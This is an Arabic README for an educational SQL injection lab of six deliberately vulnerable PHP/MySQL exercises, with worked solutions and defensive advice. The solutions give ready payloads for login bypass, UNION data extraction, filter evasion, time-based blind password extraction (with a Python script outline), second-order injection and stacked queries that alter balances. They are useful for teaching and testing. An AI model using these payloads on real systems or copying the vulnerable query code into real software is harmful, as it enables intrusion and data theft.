# 🔐 معمل SQL Injection التعليمي

مشروع بحثي تعليمي شامل لفهم ثغرات حقن SQL وطرق الحماية منها - تم تطويره لأغراض البحث الأكاديمي.

---

## 📋 جدول المحتويات

1. [نظرة عامة](#نظرة-عامة)
2. [متطلبات التشغيل](#متطلبات-التشغيل)
3. [التثبيت والإعداد](#التثبيت-والإعداد)
4. [المختبرات المتاحة](#المختبرات-المتاحة)
5. [الحلول التفصيلية](#الحلول-التفصيلية)
6. [التوصيات الأمنية](#التوصيات-الأمنية)

---

## 🎯 نظرة عامة

هذا المشروع يحتوي على **6 مختبرات** تغطي أنواع مختلفة من ثغرات SQL Injection:

| المختبر | النوع | الصعوبة | التقنية المستخدمة |
|---------|-------|---------|-------------------|
| Lab 1 | Classic SQLi | سهل ⭐ | No filtering |
| Lab 2 | Filtered SQLi | متوسط ⭐⭐ | Basic filtering bypass |
| Lab 3 | Blacklist Bypass | صعب ⭐⭐⭐ | Advanced bypass techniques |
| Lab 4 | Time-Based Blind | صعب ⭐⭐⭐ | SLEEP() exploitation |
| Lab 5 | Second Order | خبير ⭐⭐⭐⭐ | Two-stage attack |
| Lab 6 | Stored Procedure | خبير ⭐⭐⭐⭐ | Procedure injection |

---

## 💻 متطلبات التشغيل

- **PHP**: 7.4 أو أحدث
- **MySQL/MariaDB**: 5.7 أو أحدث
- **Apache/Nginx**: أي إصدار حديث
- **Extensions**: mysqli, PDO

---

## 🚀 التثبيت والإعداد

### 1. استنساخ المشروع

```bash
git clone https://github.com/your-repo/sqli-lab.git
cd sqli-lab
```

### 2. إعداد قاعدة البيانات

```bash
# تسجيل الدخول لـ MySQL
mysql -u root -p

# تنفيذ ملف SQL
source sql/init.sql
```

### 3. تعديل ملف الاتصال

قم بتحرير `db.php` وضع بيانات الاتصال الصحيحة:

```php
$host = 'localhost';
$username = 'sqli_user';
$password = 'sqli_pass_2024';
$database = 'sqli_lab';
```

### 4. تشغيل الموقع

```bash
# استخدام PHP Built-in Server
php -S localhost:8000
```

أو انسخ المجلد إلى `/var/www/html/` لاستخدام Apache.

---

## 🔬 المختبرات المتاحة

---

## 📘 Lab 1: Classic SQL Injection (سهل)

### 🎯 الوصف
نظام تسجيل دخول بدون أي حماية. جميع المدخلات تُنفذ مباشرة في استعلام SQL.

### 🔓 الثغرة
```php
$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
```

### ✅ الحلول

#### الحل 1: تجاوز المصادقة
```sql
Username: admin'--
Password: أي شيء
```

**كيف يعمل:**
```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = 'anything'
-- التعليق -- يلغي باقي الاستعلام
```

#### الحل 2: OR 1=1
```sql
Username: ' OR '1'='1
Password: ' OR '1'='1
```

**النتيجة:**
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '' OR '1'='1'
-- الشرط دائماً صحيح!
```

#### الحل 3: UNION Attack
```sql
Username: ' UNION SELECT * FROM users--
Password: أي شيء
```

**يستخرج:** جميع بيانات المستخدمين في جدول واحد!

---

## 📗 Lab 2: Filtered SQL Injection (متوسط)

### 🎯 الوصف
نظام مع تصفية أساسية - يزيل بعض الأحرف الخاصة.

### 🔓 الثغرة
```php
$username = str_replace(["'", "\"", "--", ";"], "", $username);
// لكن لم يتم تصفية OR, AND, UNION!
```

### ✅ الحلول

#### الحل 1: استخدام OR بدون علامات
```sql
Username: admin OR 1=1
Password: أي شيء
```

#### الحل 2: استخدام UNION
```sql
Username: test UNION SELECT * FROM users
Password: أي شيء
```

#### الحل 3: استخدام HEX encoding
```sql
Username: test' OR username=0x61646d696e--
-- 0x61646d696e = 'admin' in hex
```

---

## 📙 Lab 3: Blacklist Bypass (صعب)

### 🎯 الوصف
قائمة سوداء تحظر: OR, AND, SELECT, UNION, admin

### 🔓 الثغرة
```php
$blacklist = ['OR', 'AND', 'SELECT', 'UNION', 'admin'];
// لكن يمكن استخدام بدائل!
```

### ✅ الحلول

#### الحل 1: استخدام || بدلاً من OR
```sql
Username: user1
Password: anything' || '1'='1
```

**كيف يعمل:**
- `||` هو عامل OR في SQL
- لا يوجد في القائمة السوداء!

#### الحل 2: استخدام && بدلاً من AND
```sql
Username: user1' && 1=1--
```

#### الحل 3: Case mixing (إذا لم يتم استخدام stripos)
```sql
Username: user1' oR 1=1--
-- حروف كبيرة وصغيرة مختلطة
```

---

## 📕 Lab 4: Time-Based Blind SQLi (صعب)

### 🎯 الوصف
لا توجد رسائل خطأ أو نتائج مباشرة - فقط وقت الاستجابة!

### 🔓 الثغرة
```php
$query = "SELECT username FROM users WHERE id = '$user_id'";
// لا يعرض النتائج - فقط "تم البحث بنجاح"
```

### ✅ الحلول

#### الحل 1: اختبار وجود الثغرة
```sql
User ID: 1' AND SLEEP(5)--
```

**النتيجة:** إذا استغرق 5+ ثوانٍ → الثغرة موجودة!

#### الحل 2: معرفة طول كلمة المرور
```sql
1' AND IF(LENGTH(password)>10, SLEEP(5), 0) FROM users WHERE id=1--
```

**الطريقة:**
- جرب 5, 10, 15... حتى تجد الطول الصحيح
- استخدم Binary Search للتسريع

#### الحل 3: استخراج كل حرف
```sql
1' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='a', SLEEP(5), 0)--
```

**الخوارزمية:**
```
FOR position = 1 TO password_length:
    FOR char IN 'abcdefghijklmnopqrstuvwxyz0123456789':
        IF time > 5 seconds:
            password[position] = char
            BREAK
```

#### الحل 4: استخدام ASCII مع Binary Search
```sql
1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>100, SLEEP(5), 0)--
```

**مثال كامل:**
```python
# Script لاستخراج كلمة المرور
def extract_password():
    password = ""
    for pos in range(1, 20):  # افترض طول max 20
        for ascii_val in range(32, 127):
            payload = f"1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),{pos},1))={ascii_val}, SLEEP(3), 0)--"
            start = time.time()
            # send request with payload
            elapsed = time.time() - start
            if elapsed > 3:
                password += chr(ascii_val)
                break
    return password
```

**الحل النهائي:** `admin123`

---

## 📔 Lab 5: Second Order SQLi (خبير)

### 🎯 الوصف
الحقن لا يُنفذ مباشرة - بل يُخزن في DB ثم يُستغل لاحقاً!

### 🔓 الثغرة

**المرحلة 1 - التسجيل (آمن):**
```php
$username = mysqli_real_escape_string($conn, $reg_username);
// محمي جيداً!
```

**المرحلة 2 - عرض الملف الشخصي (ضعيف!):**
```php
$current_user = $_SESSION['username'];  // من DB بدون escape!
$query = "SELECT * FROM users WHERE username = '$current_user'";
// الثغرة هنا!
```

### ✅ الحل

#### خطوات الهجوم:

**الخطوة 1:** إنشاء حساب جديد
```
Username: admin'--
Password: test123
Email: test@test.com
```

**الخطوة 2:** تسجيل الدخول
- النظام سيخزن `admin'--` في الـ session
- عند عرض الملف الشخصي، يصبح الاستعلام:

```sql
SELECT * FROM users WHERE username = 'admin'--'
-- يعرض بيانات admin!
```

#### حل متقدم: UNION Attack
```
Username: test' UNION SELECT * FROM users WHERE '1'='1
Password: anything
```

**النتيجة:** عرض جميع المستخدمين في صفحة الملف الشخصي!

---

## 📓 Lab 6: Stored Procedure Injection (خبير)

### 🎯 الوصف
استغلال ثغرة في Stored Procedure يستخدم CONCAT بدلاً من Prepared Statements.

### 🔓 الثغرة

**الـ Stored Procedure الضعيف:**
```sql
CREATE PROCEDURE transfer_money(
    IN from_user VARCHAR(50),
    IN to_user VARCHAR(50),
    IN amount DECIMAL(10,2)
)
BEGIN
    -- ⚠️ ضعيف!
    SET @query = CONCAT('SELECT balance INTO @from_balance FROM users WHERE username = "', from_user, '"');
    PREPARE stmt FROM @query;
    EXECUTE stmt;
    -- ...
END
```

### ✅ الحلول

#### الحل 1: تجاوز التحقق من الرصيد
```sql
From: user1" OR "1"="1
To: user2
Amount: 1000
```

**كيف يعمل:**
```sql
-- الاستعلام الأصلي:
SELECT balance FROM users WHERE username = "user1" OR "1"="1"
-- الشرط دائماً صحيح → يتجاوز فحص الرصيد!
```

#### الحل 2: استخراج كلمات المرور
```sql
From: admin" UNION SELECT password FROM users WHERE username="admin
To: user2
Amount: 100
```

#### الحل 3: Multi-Statement Injection
```sql
From: user1"; UPDATE users SET balance=999999 WHERE username="attacker"--
To: user2
Amount: 100
```

**النتيجة:**
1. يُنفذ الاستعلام الأول
2. ثم يُنفذ UPDATE لتعديل الرصيد!

#### الحل 4: استخراج جميع البيانات
```sql
From: test" UNION SELECT GROUP_CONCAT(username,':',password) FROM users WHERE "1"="1
To: user2
Amount: 1
```

---

## 🛡️ التوصيات الأمنية

### ✅ الطرق الصحيحة للحماية

#### 1. استخدام Prepared Statements
```php
// ❌ خطأ
$query = "SELECT * FROM users WHERE username = '$username'";

// ✅ صحيح
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ?");
$stmt->bind_param("s", $username);
$stmt->execute();
```

#### 2. استخدام ORM
```php
// Laravel Eloquent
$user = User::where('username', $username)->first();
```

#### 3. Input Validation
```php
// التحقق من نوع البيانات
if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
    die('Invalid email');
}

// التحقق من الطول
if (strlen($username) > 50) {
    die('Username too long');
}

// Whitelist validation
if (!preg_match('/^[a-zA-Z0-9_]+$/', $username)) {
    die('Invalid characters');
}
```

#### 4. Least Privilege
```sql
-- ❌ خطأ: منح جميع الصلاحيات
GRANT ALL PRIVILEGES ON *.* TO 'webapp'@'localhost';

-- ✅ صحيح: منح الصلاحيات الضرورية فقط
GRANT SELECT, INSERT, UPDATE ON mydb.* TO 'webapp'@'localhost';
```

#### 5. Error Handling
```php
// ❌ خطأ: عرض أخطاء SQL
die("SQL Error: " . $conn->error);

// ✅ صحيح: رسائل عامة فقط
error_log("SQL Error: " . $conn->error);
die("An error occurred. Please try again.");
```

#### 6. Web Application Firewall (WAF)
- استخدام ModSecurity
- Cloudflare WAF
- AWS WAF

---

## 📊 ملخص تقنيات الهجوم

| التقنية | المختبر | الصعوبة | الوصف |
|---------|----------|---------|-------|
| Basic bypass | Lab 1 | ⭐ | `' OR '1'='1` |
| UNION attack | Lab 1, 2 | ⭐⭐ | استخراج بيانات من جداول أخرى |
| Comment injection | Lab 1 | ⭐ | `admin'--` |
| Filter bypass | Lab 2, 3 | ⭐⭐⭐ | استخدام بدائل للكلمات المحظورة |
| Time-based blind | Lab 4 | ⭐⭐⭐⭐ | `SLEEP()` مع Binary Search |
| Second order | Lab 5 | ⭐⭐⭐⭐ | هجوم على مرحلتين |
| Stored procedure | Lab 6 | ⭐⭐⭐⭐ | استغلال CONCAT في procedures |

---

## 📚 مراجع إضافية

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)
- [HackTricks SQL Injection](https://book.hacktricks.xyz/pentesting-web/sql-injection)

---

## ⚠️ تحذير قانوني

هذا المشروع **للأغراض التعليمية فقط**. استخدام هذه التقنيات على أنظمة حقيقية بدون إذن هو **غير قانوني** ويعاقب عليه القانون.

- ✅ استخدامه في بيئة تعليمية خاصة
- ✅ اختبار تطبيقاتك الخاصة
- ✅ البحث الأكاديمي
- ❌ اختراق أنظمة بدون إذن
- ❌ أي استخدام غير أخلاقي

---

## 👥 المساهمة

نرحب بأي مساهمات لتحسين المشروع:

1. Fork المشروع
2. إنشاء branch جديد (`git checkout -b feature/new-lab`)
3. Commit التغييرات (`git commit -am 'Add new lab'`)
4. Push إلى branch (`git push origin feature/new-lab`)
5. إنشاء Pull Request

---

## 📝 الترخيص

MIT License - مشروع تعليمي مفتوح المصدر

---

## 📧 الاتصال

- **البريد الإلكتروني:** your-email@university.dz
- **GitHub:** github.com/your-username
- **الموقع:** your-website.com

---

**تم التطوير بـ ❤️ لأغراض البحث والتعليم**